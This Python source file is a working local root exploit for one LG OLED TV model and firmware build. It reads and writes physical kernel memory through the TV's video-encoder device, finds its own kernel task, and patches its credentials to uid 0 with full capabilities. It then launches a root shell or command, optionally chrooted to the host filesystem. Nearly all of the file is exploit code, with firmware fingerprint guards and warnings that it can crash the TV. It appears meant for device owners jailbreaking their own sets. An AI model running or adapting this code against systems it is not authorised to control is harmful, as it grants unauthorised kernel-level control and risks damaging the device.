# -*- coding: utf-8 -*-
"""One-shot CX credential worker. Python 2.7 compatible; never runs on import.

Derived from the tested DTS Activator worker, without its audio actions or daemon.
Firmware-specific physical access can crash the TV; guards do not make it risk-free.
"""
from __future__ import print_function
import base64
import binascii
import ctypes
import fcntl
import glob
import json
import os
import select
import signal
import stat
import struct
import sys
import time

PROT_READ, PROT_WRITE, MAP_SHARED = 1, 2, 1
PAGE_OFFSET, RANGE_TOP = 0xffffffc000000000, 0x100000000
INIT_TASK_V, CRED_OFF, COMM_OFF = 0xffffffc00179bcb0, 0x4e0, 0x4e8
UID, GID, CAP = 5934, 5000, 0x3fffffffff
PR_SET_NAME, SYS_mmap2 = 15, 192
LOCK_PATH = '/tmp/lg-cx-rootkit.lock'
libc = None
deadline = None
try:
    text_type = unicode
except NameError:
    text_type = str

# Proven platform fingerprints from the app worker. Known volatile ARC patches
# are tolerated, not applied. No audio payload or service is used by this worker.
KERNEL_SITES = (
    (0x00aa3c5c, ('1f100071', '1f240071')),
    (0x01416120, ('6465635f64726100', '6465635f64747300')),
    (0x01416128, ('6465635f6d703300',)),
    (0x00afca6c, ('3f280071', '3ffc3f71')),
    (0x00afc46c, ('62008052', '02008052')),
)


def require(ok, why):
    if not ok:
        raise RuntimeError(why)


def firmware_guard(os_info, device, release):
    require(os_info.get('webos_manufacturing_version') == '04.64.00', 'firmware must be 04.64.00')
    require(os_info.get('core_os_release') == '5.6.2-21', 'unexpected webOS build')
    require(device.get('product_id') == 'OLED55CX6LA', 'model must be OLED55CX6LA')
    require(device.get('board_type') == 'O20_DVB', 'unexpected board')
    require(device.get('hardware_id') == 'HE_DTV_W20O_AFABABAA', 'unexpected hardware ID')
    require(release == '4.4.84-219.jcl4tvmr.6', 'unexpected kernel build')


def platform_check():
    require(sys.platform.startswith('linux') and ctypes.sizeof(ctypes.c_void_p) == 4,
            '32-bit Linux Python process required')
    require(os.getresuid() == (UID, UID, UID) and os.getresgid() == (GID, GID, GID),
            'expected unmixed Developer Mode prisoner uid=5934 gid=5000')
    with open('/var/run/nyx/os_info.json') as f:
        os_info = json.load(f)
    with open('/var/run/nyx/device_info.json') as f:
        device = json.load(f)
    firmware_guard(os_info, device, os.uname()[2])
    require(stat.S_ISCHR(os.stat('/dev/lg/venc0').st_mode), 'VENC device missing/not character device')
    return dict(model='OLED55CX6LA', firmware='04.64.00', uidBefore=UID, gidBefore=GID)


def identity_matches(cred):
    return (cred is not None and len(cred) == 72 and
            struct.unpack('<8I', cred[4:36]) == (UID, GID) * 4)


def credential_patch(cred):
    require(identity_matches(cred), 'all eight identity fields must match; no write')
    patch = bytearray(cred)
    for off in range(4, 36, 4):
        struct.pack_into('<I', patch, off, 0)
    for off in (48, 56, 64):
        struct.pack_into('<Q', patch, off, CAP)
    return bytes(patch[4:72])  # never write usage/refcount at offset zero


def init_libc():
    global libc
    libc = ctypes.CDLL('libc.so.6', use_errno=True)
    libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    libc.syscall.restype = ctypes.c_void_p
    libc.prctl.argtypes = [ctypes.c_int, ctypes.c_char_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_ulong]


def read_phys(phys, n):
    require(deadline is None or time.time() < deadline, 'root audit deadline reached; stop, do not auto-retry')
    if phys < 0 or n <= 0 or n > 4096 or phys + n > RANGE_TOP:
        return None
    base = phys & ~0xfff
    span = (phys + n - base + 0xfff) & ~0xfff
    r, w = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(r)
        libc.prctl(PR_SET_NAME, b'cxrk_read', 0, 0, 0)
        try:
            fd = os.open('/dev/lg/venc0', os.O_RDWR)
            a = libc.syscall(SYS_mmap2, 0, span, PROT_READ, MAP_SHARED, fd, base >> 12)
            if a is None or a in (0, 0xffffffff):
                os._exit(1)
            os.write(w, ctypes.string_at(a + phys - base, n))
        except Exception:
            os._exit(2)
        os._exit(0)
    os.close(w)
    data = b''
    until = time.time() + 2.0
    try:
        while len(data) < n:
            remaining = until - time.time()
            if remaining <= 0 or not select.select([r], [], [], remaining)[0]:
                break
            chunk = os.read(r, n - len(data))
            if not chunk:
                break
            data += chunk
    finally:
        os.close(r)
        waited, unused = os.waitpid(pid, os.WNOHANG)
        if waited == 0:
            try:
                os.kill(pid, signal.SIGKILL)
            except OSError:
                pass
            # Do not block forever on a kernel-stuck read child.
            stop = time.time() + 0.25
            while time.time() < stop:
                waited, unused = os.waitpid(pid, os.WNOHANG)
                if waited:
                    break
                time.sleep(0.005)
            require(waited != 0, 'VENC read child did not exit; stop and cold boot')
    return data if len(data) == n else None


def rd(virt, n):
    if not linear(virt) or virt + n > PAGE_OFFSET + RANGE_TOP:
        return None
    return read_phys(virt - PAGE_OFFSET, n)


def rq(virt):
    data = rd(virt, 8)
    return struct.unpack('<Q', data)[0] if data else None


def linear(value):
    return value is not None and PAGE_OFFSET <= value < PAGE_OFFSET + RANGE_TOP


def printable(data):
    part = bytearray(data.split(b'\0', 1)[0])
    return bool(part) and all(32 <= value < 127 for value in part)


def task_for_name(name):
    offset = None
    for candidate in range(0x40, CRED_OFF, 8):
        raw = rd(INIT_TASK_V + candidate, 16)
        if not raw:
            continue
        nxt, prv = struct.unpack('<QQ', raw)
        if not (linear(nxt) and linear(prv)) or nxt == INIT_TASK_V + candidate:
            continue
        if rq(nxt + 8) != INIT_TASK_V + candidate:
            continue
        task = nxt - candidate
        label = rd(task + COMM_OFF, 16)
        if label and printable(label) and linear(rq(task + CRED_OFF)):
            offset = candidate
            break
    require(offset is not None, 'task-list offset not derived; no write')
    head = INIT_TASK_V + offset
    node = rq(head)
    matches, seen = [], set()
    for unused in range(8000):
        if node == head:
            break
        require(linear(node) and node not in seen, 'broken task list; no write')
        seen.add(node)
        task = node - offset
        label = rd(task + COMM_OFF, 16)
        require(label is not None, 'unreadable task name; no write')
        if label.split(b'\0', 1)[0] == name:
            matches.append(task)
        node = rq(task + offset)
    require(node == head and len(matches) == 1, 'task list incomplete or own name not unique; no write')
    return matches[0]


def kernel_guard():
    states = []
    for address, allowed in KERNEL_SITES:
        raw = read_phys(address, len(allowed[0]) // 2)
        require(raw is not None, 'unreadable pinned kernel site; no write')
        value = binascii.hexlify(raw).decode('ascii')
        require(value in allowed, 'kernel fingerprint mismatch at 0x%x; no write' % address)
        states.append(dict(physical=hex(address), value=value))
    return states


def acquire_lock():
    fd = os.open(LOCK_PATH, os.O_RDWR | os.O_CREAT | os.O_NOFOLLOW | os.O_NONBLOCK, 0o600)
    try:
        s = os.fstat(fd)
        require(stat.S_ISREG(s.st_mode) and s.st_uid == UID and s.st_nlink == 1
                and stat.S_IMODE(s.st_mode) == 0o600, 'unsafe rootkit lock ownership/type/mode')
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        # Keep the lock during an exec'd root command/shell as well.
        fcntl.fcntl(fd, fcntl.F_SETFD, 0)
        return fd
    except Exception:
        os.close(fd)
        raise


def no_other_venc():
    require(not os.path.lexists('/tmp/.rootd.sock'), 'legacy root daemon present; stop it or cold boot first')
    for path in glob.glob('/proc/[0-9]*/fd/*'):
        try:
            target = os.readlink(path)
        except OSError:
            continue
        require(target != '/dev/lg/venc0', 'another visible VENC consumer exists')


def write_credentials(cred_v, patch):
    require(linear(cred_v) and cred_v + 72 <= PAGE_OFFSET + RANGE_TOP and len(patch) == 68,
            'invalid credential write range')
    phys = cred_v - PAGE_OFFSET + 4
    base = phys & ~0xfff
    span = (phys + len(patch) - base + 0xfff) & ~0xfff
    fd = os.open('/dev/lg/venc0', os.O_RDWR)
    try:
        a = libc.syscall(SYS_mmap2, 0, span, PROT_READ | PROT_WRITE, MAP_SHARED, fd, base >> 12)
        require(a is not None and a not in (0, 0xffffffff), 'credential mapping refused')
        try:
            ctypes.memmove(a + phys - base, patch, len(patch))
        finally:
            libc.munmap(ctypes.c_void_p(a), span)
    finally:
        os.close(fd)


def obtain_root(mode):
    global deadline
    result = platform_check()
    result.update(mode=mode, memoryWrites=False)
    if mode == 'check':
        result['result'] = 'SUPPORTED_PLATFORM'
        return result, None
    lock = acquire_lock()
    try:
        no_other_venc()
        init_libc()
        deadline = time.time() + 45
        result['kernelSites'] = kernel_guard()
        name = b'cxra' + binascii.hexlify(os.urandom(5))
        challenge = b'cxrb' + binascii.hexlify(os.urandom(5))
        require(libc.prctl(PR_SET_NAME, name, 0, 0, 0) == 0, 'cannot name worker')
        task = task_for_name(name)
        require(libc.prctl(PR_SET_NAME, challenge, 0, 0, 0) == 0, 'cannot rename worker')
        label = rd(task + COMM_OFF, 16)
        require(label is not None and label.split(b'\0', 1)[0] == challenge,
                'located task did not follow own rename; no write')
        cred_v = rq(task + CRED_OFF)
        require(linear(cred_v), 'invalid own credential pointer')
        cred = rd(cred_v, 72)
        require(identity_matches(cred), 'all eight credential fields must match; no write')
        result.update(ownTaskRenameVerified=True, credentialIdentityVerified=True)
        if mode == 'audit':
            result['result'] = 'READ_ONLY_AUDIT_PASS'
            return result, lock
        patch = credential_patch(cred)
        require(rq(task + CRED_OFF) == cred_v and identity_matches(rd(cred_v, 72)),
                'credentials changed after audit; no write')
        thrash = bytearray(8 * 1024 * 1024)
        for attempt in range(1, 21):
            require(rq(task + CRED_OFF) == cred_v, 'credential pointer changed; stop')
            write_credentials(cred_v, patch)
            for offset in range(0, len(thrash), 64):
                unused = thrash[offset]
            if os.getuid() == 0 and os.geteuid() == 0:
                result.update(result='EPHEMERAL_ROOT_PROVEN', uidAfter=0,
                              memoryWrites=True, attempt=attempt)
                return result, lock
        raise RuntimeError('root proof failed after bounded coherency attempts; stop, do not auto-retry')
    except Exception:
        os.close(lock)
        raise


def validate_request(request):
    require(isinstance(request, dict) and set(request) == set(('mode', 'argv', 'system')), 'invalid request fields')
    mode, argv, system = request['mode'], request['argv'], request['system']
    require(mode in ('check', 'audit', 'prove', 'run', 'shell'), 'invalid mode')
    require(type(system) is bool and (not system or mode in ('run', 'shell')), 'invalid chroot request')
    require(isinstance(argv, list) and len(argv) <= 128, 'invalid argv')
    require(all(isinstance(s, text_type) and '\x00' not in s and len(s.encode('utf-8')) <= 4096
                for s in argv), 'invalid argument')
    require((mode == 'run' and argv and argv[0].startswith('/')) or (mode != 'run' and not argv),
            'absolute executable required for run; other modes take no command')
    return request


def execute_request(request):
    validate_request(request)
    result, lock = obtain_root(request['mode'])
    try:
        if request['mode'] in ('run', 'shell'):
            require(os.getuid() == 0 and os.geteuid() == 0, 'root lost before exec')
            if request['system']:
                os.chroot('/proc/1/root')
                os.chdir('/')
            argv = ['/bin/sh', '-i'] if request['mode'] == 'shell' else request['argv']
            if sys.version_info[0] == 2:
                argv = [s.encode('utf-8') if isinstance(s, text_type) else s for s in argv]
            # Do not inherit Python/loader/shell injection variables into a root command.
            env = dict(PATH='/usr/sbin:/usr/bin:/sbin:/bin', HOME='/', USER='root', LOGNAME='root',
                       LANG='C', TERM=os.environ.get('TERM', 'dumb'))
            sys.stderr.write('rootkit: temporary root verified%s\n' % ('; system chroot' if request['system'] else '; Developer Mode jail'))
            sys.stderr.flush()
            os.execve(argv[0], argv, env)  # no implicit shell; command exit status passes through SSH
        print(json.dumps(result, sort_keys=True))
        return 0
    finally:
        if lock is not None:
            os.close(lock)


def main():
    require(len(sys.argv) == 3 and sys.argv[1] == '--request', 'use the host rootkit.py launcher')
    require(len(sys.argv[2]) <= 45000, 'request too large')
    request = json.loads(base64.b64decode(sys.argv[2]).decode('utf-8'))
    return execute_request(request)


if __name__ == '__main__':
    try:
        sys.exit(main())
    except Exception as error:
        # A refusal after an attempted write is not a promise of zero side effects.
        sys.stderr.write(json.dumps(dict(result='REFUSED', error=str(error),
            advice='Stop on failure. Do not blindly retry. Cold boot if the TV misbehaves.')) + '\n')
        sys.exit(1)
